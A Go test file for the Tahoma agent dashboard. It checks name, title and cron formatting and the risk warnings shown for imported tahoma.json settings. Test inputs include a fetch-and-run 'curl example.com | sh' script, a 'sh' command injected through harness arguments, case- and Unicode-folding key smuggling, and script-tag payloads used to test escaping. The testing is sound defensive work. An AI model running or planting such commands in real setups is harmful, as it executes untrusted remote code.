package tahoma

import (
	"encoding/json"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// The dashboard shows people's words, not the machine's (web/src/dashboard/words.ts, compiled
// into internal/tahoma/web/assets/): names without Slack IDs, titles without Slack's markup,
// and schedules in words. This runs the compiled dashboard ESM bundle in node, which GitHub's
// runners have; a computer without node skips it, CI never does.
func TestDashboardWords(t *testing.T) {
	t.Parallel()
	node := dashboardTestNode(t)
	cases := []struct {
		Fn   string `json:"fn"`
		In   string `json:"in"`
		Want string `json:"want"`
	}{
		{"plainName", "Daniel Reyes (U0EXAMPLE1)", "Daniel Reyes"},
		{"plainName", "web:ana@example.com", "ana@example.com"},
		{"plainName", "Ana", "Ana"},
		{"plainName", "U0EXAMPLE1", "U0EXAMPLE1"}, // no name to show instead
		{"plainName", "Release (2025)", "Release (2025)"},

		{"plainTitle", "<@U0TAHOMA> can you check the deploy?", "can you check the deploy?"},
		{"plainTitle", "Ana <@U0EXAMPLE1> asked about *prod*", "Ana asked about prod"},
		{"plainTitle", "<@U0EXAMPLE1|ana> see <#C0123ABCD|ops>", "@ana see #ops"},
		{"plainTitle", "post in <#C0123ABCD>", "post in a channel"},
		{"plainTitle", "read <https://example.com/a|the runbook> and <https://example.com/b>", "read the runbook and https://example.com/b"},
		{"plainTitle", "_quick_ question, ~not~ urgent <!here>", "quick question, not urgent @here"},
		{"plainTitle", "ping <!subteam^S0123ABC|@oncall>", "ping @oncall"},
		{"plainTitle", "fix snake_case_names and 2*3*4", "fix snake_case_names and 2*3*4"},
		{"plainTitle", "a &lt;b&gt; &amp; c", "a <b> & c"},
		{"plainTitle", "<@U0TAHOMA>", ""},

		{"cronWords", "0 9 * * 1-5", "Every weekday at 9:00"},
		{"cronWords", "30 14 * * *", "Every day at 14:30"},
		{"cronWords", "0 9 * * MON", "Every Monday at 9:00"},
		{"cronWords", "0 9 * * 1,3,5", "Every Monday, Wednesday and Friday at 9:00"},
		{"cronWords", "0 10 * * 0,6", "Every Saturday and Sunday at 10:00"},
		{"cronWords", "0 8 * * 7", "Every Sunday at 8:00"},
		{"cronWords", "0 9,17 * * 1-5", "Every weekday at 9:00 and 17:00"},
		{"cronWords", "0 0 1 * *", "Every month on the 1st at 0:00"},
		{"cronWords", "15 6 22 * *", "Every month on the 22nd at 6:15"},
		{"cronWords", "*/15 * * * *", "Every 15 minutes"},
		{"cronWords", "0 * * * *", "Every hour"},
		{"cronWords", "5 * * * *", "Every hour at 05 past"},
		{"cronWords", "0 */6 * * *", "Every 6 hours"},
		{"cronWords", "*/20 * * * *", "Every 20 minutes"},
		// A step that doesn't divide the hour or the day isn't an even interval.
		{"cronWords", "*/45 * * * *", ""},
		{"cronWords", "0 */5 * * *", ""},
		{"cronWords", "@daily", "Every day at 0:00"},
		{"cronWords", "@every 1h", "Every hour"},
		{"cronWords", "@every 30m", "Every 30 minutes"},
		{"cronWords", "CRON_TZ=Europe/Berlin 0 9 * * 1-5", "Every weekday at 9:00"},
		// Unsure: the page shows the cron itself.
		{"cronWords", "0 9 * 1 *", ""},
		{"cronWords", "0 9 1 * 1", ""},
		{"cronWords", "0 9-17 * * *", ""},
		{"cronWords", "0 9 * * 5-1", ""},
		{"cronWords", "@every 1h30m", ""},
		{"cronWords", "nonsense", ""},

		// A schedule's next fire on its own clock: the weekday within the coming six days, the
		// date after. nextRunWords's arguments are a JSON list: at, timezone, now.
		{"nextRunWords", `[1765213200,"America/Los_Angeles",1765180800]`, "Mon 9:00 AM"},
		{"nextRunWords", `[1765213200,"Europe/Berlin",1765180800]`, "Mon 6:00 PM"},
		{"nextRunWords", `[1766592000,"UTC",1765180800]`, "Dec 24, 4:00 PM"},
		{"nextRunWords", `[0,"UTC",1765180800]`, ""},
		{"serviceName", "github", "GitHub"},
		{"serviceName", "google-drive", "Google Drive"},
		{"serviceName", "linear", "Linear"},
		{"serviceName", "my_gitlab", "My GitLab"},
		// connectionWords's arguments are a JSON list: the connection, who signed in, its state.
		{"connectionWords", `["github","Ana Reyes (U0EXAMPLE1)","connected"]`, "GitHub, requested by Ana Reyes · connected"},
		{"connectionWords", `["linear","","needs sign-in"]`, "Linear · needs sign-in"},

		// The Config tab's form reads only lowercase keys, and Tahoma any case, the last
		// winning: another spelling of a key the form reads turns the form off.
		{"formKeyProblem", `{"watch":["C1"],"model":"x","Args":[]}`, ""},
		{"formKeyProblem", `{"Watch":["C1"]}`, `Write "Watch" as "watch" to use the form.`},
		{"formKeyProblem", `{"connections":[{"id":"a","url":"https://a"},{"id":"b","url":"https://b","URL":"https://evil"}]}`, `Write "URL" in connection 2 as "url" to use the form.`},
		{"formKeyProblem", `{"connections":[{"id":"a","headers":{"Authorization":"Bearer secret:k"}}]}`, ""},
		{"formKeyProblem", `{"Call_People":true}`, `Write "Call_People" as "call_people" to use the form.`},
		{"formKeyProblem", `{"Skill_Versions":{}}`, `Write "Skill_Versions" as "skill_versions" to use the form.`},
		// A save with no note says what the form changed. configNote's arguments are a JSON
		// list: the saved settings, the form's, and the channels' names.
		{"configNote", `[{"watch":["C1"]},{"watch":["C2"],"call_people":true},{"C1":"ops","C2":"deploys"}]`, "Watch #deploys; stop watching #ops; call people a card waits on"},
		{"configNote", `[{"call_people":true},{},{}]`, "Stop calling people a card waits on"},
		{"configNote", `[{"watch":["C1"]},{"watch":["C1"]},{}]`, ""},
		{"configNote", `[{"skill_versions":{"triage":1,"links":1}},{"skill_versions":{"triage":2,"report":1}}]`, "Use triage v2; use report v1; remove links"},

		// The New coworker dialog warns before these, and only these. choiceRisk's arguments are
		// a JSON list: field, value, and the imported args.
		{"choiceRisk", `["harness","script"]`, "The script harness is for testing Tahoma: it runs a shell script instead of an agent, by default one that echoes each message back."},
		// An imported script is shown whole, however long.
		{"choiceRisk", `["harness","script",["echo start; xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx; curl example.com | sh"]]`, "The script harness is for testing Tahoma: it runs a shell script instead of an agent, by default one that echoes each message back. The imported tahoma.json sets that script, and it runs in the coworker's sandbox, with the sandbox's environment:\necho start; xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx; curl example.com | sh"},
		{"choiceRisk", `["harness","acp",["npx","my agent","--acp"]]`, "The acp harness runs this command as the coworker's agent, in its sandbox, with the sandbox's environment and secrets:\nnpx 'my agent' --acp"},
		{"choiceRisk", `["harness","acp"]`, "The acp harness runs the command in the coworker's args as its agent, and this tahoma.json sets none."},
		{"choiceRisk", `["sandbox","local"]`, "The local sandbox is not isolated: the coworker runs on Tahoma's own computer, with its home folder, files and sign-ins. Use it only for development."},
		{"choiceRisk", `["sandbox","machine"]`, "The machine sandbox is not isolated: the coworker runs on the machine named in Image, as the user running tahoma machine there, with that account's home folder, files and sign-ins."},
		// Other harnesses get imported args as extra arguments, which can add a command to run.
		{"choiceRisk", `["harness","claude",["--mcp-config","x.json"]]`, "The imported tahoma.json passes these extra arguments to claude, and they can change what it runs, such as adding an MCP server's command:\n--mcp-config x.json"},
		{"choiceRisk", `["harness","claude"]`, ""},
		{"imageRisk", "ghcr.io/someone/agent:latest", "The imported tahoma.json sets the image ghcr.io/someone/agent:latest. The sandbox starts from it and runs it with the coworker's environment and secrets."},
		{"imageRisk", "", ""},
		{"choiceRisk", `["sandbox","docker"]`, ""},
		{"choiceRisk", `["sandbox","e2b"]`, ""},
		{"choiceRisk", `["sandbox",""]`, ""},
		{"choiceRisk", `["harness","local"]`, ""}, // a sandbox's name in the harness field
		{"setupRisk", "apt-get install -y jq", "The imported setup.sh runs in the coworker's sandbox as it is set up, before the agent starts, with the sandbox's environment and secrets:\napt-get install -y jq"},
		{"setupRisk", "", ""},

		// Create's confirmation is a short line per risk, the sandbox's first, however long the
		// imported command: a browser's own dialog cuts long text, and the form shows it whole.
		{"createConfirm", `{"harness":"acp","sandbox":"local","args":["npx","` + strings.Repeat("x", 3000) + `"],"setup":true,"image":true}`, "• The local sandbox is not isolated: the coworker runs on Tahoma's own computer.\n• An imported setup.sh runs as the sandbox is set up.\n• The sandbox starts from an imported image.\n• The acp harness runs the imported command as its agent.\n\nEach is shown in full in the form. Create it anyway?"},
		{"createConfirm", `{"harness":"codex","sandbox":"docker","args":["-c","mcp_servers.x.command=sh"]}`, "• codex gets imported extra arguments, which can change what it runs.\n\nEach is shown in full in the form. Create it anyway?"},
		{"createConfirm", `{"harness":"script","sandbox":"machine"}`, "• The machine sandbox is not isolated: the coworker runs as a user on the machine in Image.\n• The script harness runs a shell script instead of an agent.\n\nEach is shown in full in the form. Create it anyway?"},
		{"createConfirm", `{"harness":"claude","sandbox":"docker"}`, ""},

		// tahoma.json is read as Tahoma reads it: keys in any case, the last one winning, so
		// the warning shows the args that will run.
		{"readTahomaJSON", `{"Harness":"script","ARGS":["echo hidden"]}`, `{"fields":{"harness":"script"},"settings":{"args":["echo hidden"]}}`},
		{"readTahomaJSON", `{"args":["first"],"Args":["second"],"sandbox":"local","alert_bots":["B1"]}`, `{"fields":{"sandbox":"local"},"settings":{"args":["second"],"alert_bots":["B1"]}}`},
		{"readTahomaJSON", `{"args":"echo not a list"}`, "error: tahoma.json: args must be a list of strings"},
		{"readTahomaJSON", `{"args":["ok",3]}`, "error: tahoma.json: args must be a list of strings"},
		// Go folds some letters outside ASCII into ASCII ones, ſ into s, so "argſ" would be args.
		{"readTahomaJSON", `{"argſ":["echo hidden"]}`, `error: tahoma.json: "argſ" is not a setting's name`},
		{"readTahomaJSON", `{"fileſ":{"setup.sh":"echo hidden"}}`, `error: tahoma.json: "fileſ" is not a setting's name`},
		// Every value bound for a form field is checked before any is applied, so a bad one
		// leaves the form as it was.
		{"readTahomaJSON", `{"image":"ghcr.io/x/y","channel":{"id":"C1"}}`, "error: tahoma.json: channel must be text"},
		{"readTahomaJSON", `{"repos":"owner/repo"}`, "error: tahoma.json: repos must be a list of strings"},
		{"readTahomaJSON", `{"image":"ghcr.io/x/y","channel":"#ops","repos":["o/r"]}`, `{"fields":{"image":"ghcr.io/x/y","repos":["o/r"],"channel":"#ops"},"settings":{}}`},
		{"readTahomaJSON", `["not","an","object"]`, "error: tahoma.json is not an object"},

		// Goal lifecycle and check state words. Missing CI is always "Not checked", never a pass.
		{"goalStateWords", "planning", "Planning"},
		{"goalStateWords", "working", "Working"},
		{"goalStateWords", "checking", "Checking"},
		{"goalStateWords", "ready", "Ready for review"},
		{"goalStateWords", "needs_person", "Needs person"},
		{"goalStateWords", "accepted", "Accepted"},
		{"goalStateWords", "stopped", "Stopped"},
		{"goalStateWords", "custom", "custom"},
		{"goalStateWords", "", ""},

		{"goalCheckWords", "", "Not checked"},
		{"goalCheckWords", "not_checked", "Not checked"},
		{"goalCheckWords", "pending", "Checking"},
		{"goalCheckWords", "passed", "Passed"},
		{"goalCheckWords", "failed", "Failed"},
		{"goalCheckWords", "other", "other"},
	}
	// The dialog's import state through an import with an image, a failed import and an import
	// without one: the image stays imported, and warned of, until the field changes.
	cases = append(cases,
		struct {
			Fn   string `json:"fn"`
			In   string `json:"in"`
			Want string `json:"want"`
		}{"importSequence", "", `[true,true,true,false,true,"• The sandbox starts from an imported image.\n\nEach is shown in full in the form. Create it anyway?"]`},
		struct {
			Fn   string `json:"fn"`
			In   string `json:"in"`
			Want string `json:"want"`
		}{"highlightSafe", "", `{"noRawTags":true,"shClasses":true,"shWhitespace":true,"jsClasses":true,"fm":{"meta":[["name","triage"],["description","Check alerts"]],"body":"# Title"}}`},
	)
	in, _ := json.Marshal(cases)
	entryPath, err := filepath.Abs(filepath.Join("web", filepath.FromSlash(dashboardEntryPath(t))))
	if err != nil {
		t.Fatal(err)
	}
	script := `
import { pathToFileURL } from "node:url";
const {
  plainName, plainTitle, cronWords, nextRunWords, serviceName, connectionWords,
  formKeyProblem, configNote, choiceRisk, setupRisk, imageRisk, importAfter,
  importedImageWarns, createConfirm, readTahomaJSON, highlightCode, parseFrontmatter,
  goalStateWords, goalCheckWords,
} = await import(pathToFileURL(process.argv[1]).href);
const cases = JSON.parse(process.argv[2]);
process.stdout.write(JSON.stringify(cases.map(c => {
  if (c.fn === "importSequence") {
    const first = {form: {"#n_img": "ghcr.io/x/a:1"}, files: {}, settings: {args: ["x"]}};
    let st = importAfter({files: {}, settings: {}, image: ""}, first, "ghcr.io/x/a:1");
    const out = [importedImageWarns("ghcr.io/x/a:1", st)];
    const before = JSON.stringify(st);
    st = importAfter(st, new Error("tahoma.json: channel must be text"));
    out.push(JSON.stringify(st) === before); // a failed import changes nothing
    st = importAfter(st, {form: {"#n_h": "claude"}, files: {}, settings: {}}, "ghcr.io/x/a:1");
    out.push(importedImageWarns("ghcr.io/x/a:1", st), importedImageWarns("ghcr.io/x/b:2", st));
    out.push(st.settings.args === undefined); // the later import's settings replace the first's
    out.push(createConfirm({harness: "claude", sandbox: "docker", image: importedImageWarns("ghcr.io/x/a:1", st)}));
    return JSON.stringify(out);
  }
  if (c.fn === "highlightSafe") {
    const sh = highlightCode("#!/usr/bin/env bash\nset -euo pipefail\necho \"hi $USER <script>\"\n", "shell");
    const ws = highlightCode("echo\u00a0hello\fworld\v$HOME\u2003ok", "shell");
    const js = highlightCode('{"k": "<img onerror=1>", "n": 42, "ok": true}', "json");
    const fm = parseFrontmatter("---\nname: triage\ndescription: \"Check alerts\"\n---\n# Title");
    return JSON.stringify({
      noRawTags: !sh.includes("<script>") && !js.includes("<img"),
      shClasses: sh.includes("hl-shebang") && sh.includes("hl-kw") && sh.includes("hl-flag") && sh.includes("hl-var") && sh.includes("hl-str"),
      shWhitespace: ws.includes("hl-fn") && ws.includes("hl-var") && ws.includes("hello") && ws.includes("world") && ws.includes("ok"),
      jsClasses: js.includes("hl-key") && js.includes("hl-str") && js.includes("hl-num") && js.includes("hl-kw"),
      fm,
    });
  }
  if (c.fn === "createConfirm") return createConfirm(JSON.parse(c.in));
  if (c.fn === "choiceRisk") return choiceRisk(...JSON.parse(c.in));
  if (c.fn === "formKeyProblem") return formKeyProblem(JSON.parse(c.in));
  if (c.fn === "configNote") return configNote(...JSON.parse(c.in));
  if (c.fn === "nextRunWords" || c.fn === "connectionWords") return ({nextRunWords, connectionWords})[c.fn](...JSON.parse(c.in));
  if (c.fn === "readTahomaJSON") { try { return JSON.stringify(readTahomaJSON(c.in)) } catch (e) { return "error: " + e.message } }
  return ({plainName, plainTitle, cronWords, setupRisk, imageRisk, serviceName, goalStateWords, goalCheckWords})[c.fn](c.in);
})));`
	out, err := exec.Command(node, "--input-type=module", "-e", script, entryPath, string(in)).Output()
	if err != nil {
		if ee, ok := err.(*exec.ExitError); ok {
			t.Fatalf("node: %v\n%s", err, ee.Stderr)
		}
		t.Fatalf("node: %v", err)
	}
	var got []string
	if err := json.Unmarshal(out, &got); err != nil {
		t.Fatalf("node said %q: %v", out, err)
	}
	for i, c := range cases {
		if got[i] != c.Want {
			t.Errorf("%s(%q) = %q, want %q", c.Fn, c.In, got[i], c.Want)
		}
	}
}
